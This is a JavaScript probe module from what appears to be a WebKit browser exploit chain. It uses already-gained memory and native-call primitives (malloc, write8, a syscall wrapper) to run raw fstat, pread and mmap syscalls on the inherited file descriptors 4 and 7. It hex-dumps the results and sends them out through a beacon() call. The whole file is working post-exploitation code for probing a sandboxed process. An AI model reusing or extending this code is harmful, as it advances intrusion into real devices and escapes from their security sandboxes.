// probe275 — identify fd 4/7: fstat, pread, mmap (MAP_SHARED).
// fd 3 is the WebKit IPC socketpair. fd 4/7 are open non-sockets with
// FIONREAD=ENOTTY, consistent with shared-memory files or devices.
const P275_FDS = [4, 7];

globalThis.POC_ROUNDS = 1;
globalThis.POC_QUIET = false;

let P275_st = [], P275_buf = [], P275_addr = [];

function poc_prepare() {
  P275_st = [malloc(0x80), malloc(0x80)];
  P275_buf = [malloc(0x20), malloc(0x20)];
  for (const p of P275_st) for (let i = 0; i < 0x80; i++) write8(p + i, 0);
  for (const p of P275_buf) for (let i = 0; i < 0x20; i++) write8(p + i, 0);
  globalThis.PROBE_OUTPUTS = [];
}
function poc_run() {
  const t = native_context.targets;
  const calls = [
    { rax: 189, address: t.syscall_wrapper, args: [P275_FDS[0], P275_st[0]], tag: 'st4' },
    { rax: 189, address: t.syscall_wrapper, args: [P275_FDS[1], P275_st[1]], tag: 'st7' },
    { rax: 475, address: t.syscall_wrapper, args: [P275_FDS[0], P275_buf[0], 0x20, 0], tag: 'pr4' },
    { rax: 475, address: t.syscall_wrapper, args: [P275_FDS[1], P275_buf[1], 0x20, 0], tag: 'pr7' },
    { rax: 477, address: t.syscall_wrapper, args: [0, 0x1000, 3, 1, P275_FDS[0], 0], tag: 'mm4' },
    { rax: 477, address: t.syscall_wrapper, args: [0, 0x1000, 3, 1, P275_FDS[1], 0], tag: 'mm7' },
    { address: t.errno_fn, args: [], tag: 'errno' },
  ];
  return calls;
}
function poc_done() { return true; }
function poc_finish() {
  const base = native_context.stage.backing;
  const g = (idx) => stage_view.getUint32(0xc000 + idx * 8, true) | 0;
  const ghi = (idx) => stage_view.getUint32(0xc000 + idx * 8 + 4, true) | 0;
  const hex = (addr, n) => {
    let s = '';
    for (let i = 0; i < n; i++) s += ('0' + stage_view.getUint8(addr - base + i).toString(16)).slice(-2);
    return s;
  };
  const st4 = g(1), st7 = g(2), pr4 = g(3), pr7 = g(4), mm4 = g(5), mm7 = g(6);
  const mm4full = ghi(5) * 4294967296 + (mm4 >>> 0);
  const mm7full = ghi(6) * 4294967296 + (mm7 >>> 0);
  let map4 = '', map7 = '';
  try { if (mm4full > 0) map4 = hex(mm4full, 0x10); } catch (e) {}
  try { if (mm7full > 0) map7 = hex(mm7full, 0x10); } catch (e) {}
  beacon('P275', `st4=${st4}|s4=${hex(P275_st[0], 0x40)}|st7=${st7}|s7=${hex(P275_st[1], 0x40)}|pr4=${pr4}|d4=${hex(P275_buf[0], 0x10)}|pr7=${pr7}|d7=${hex(P275_buf[1], 0x10)}|mm4=0x${mm4full.toString(16)}|m4=${map4}|mm7=0x${mm7full.toString(16)}|m7=${map7}`);
}
